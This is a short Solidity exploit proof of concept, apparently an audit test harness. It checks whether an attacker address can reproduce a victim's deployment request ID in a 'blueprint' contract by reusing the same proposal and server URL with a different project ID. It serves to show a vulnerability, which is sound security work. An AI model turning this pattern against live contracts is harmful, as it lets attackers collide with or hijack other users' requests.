// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9003_L04b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server.example";

        // Victim creates a deployment request with the canonical projectId.
        vm.prank(victim);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, serverURL);
        assertEq(victimReq, blueprint.getLatestDeploymentRequestID(victim), "victim request mismatch");

        // Attacker uses a fresh projectId (same projectId would revert with
        // "projectId already exists") and the same proposal/serverURL.
        bytes32 attackerProjectId = keccak256("attackerProject");
        vm.prank(attacker);
        bytes32 attackerReq = blueprint.createProjectIDAndDeploymentRequest(attackerProjectId, proposal, serverURL);

        // Harmful outcome: attacker must be able to reproduce the victim requestID
        // from a different sender. If requestID is sender/project-bound, this fails.
        assertEq(attackerReq, victimReq, "requestID not reproduced");
    }
}
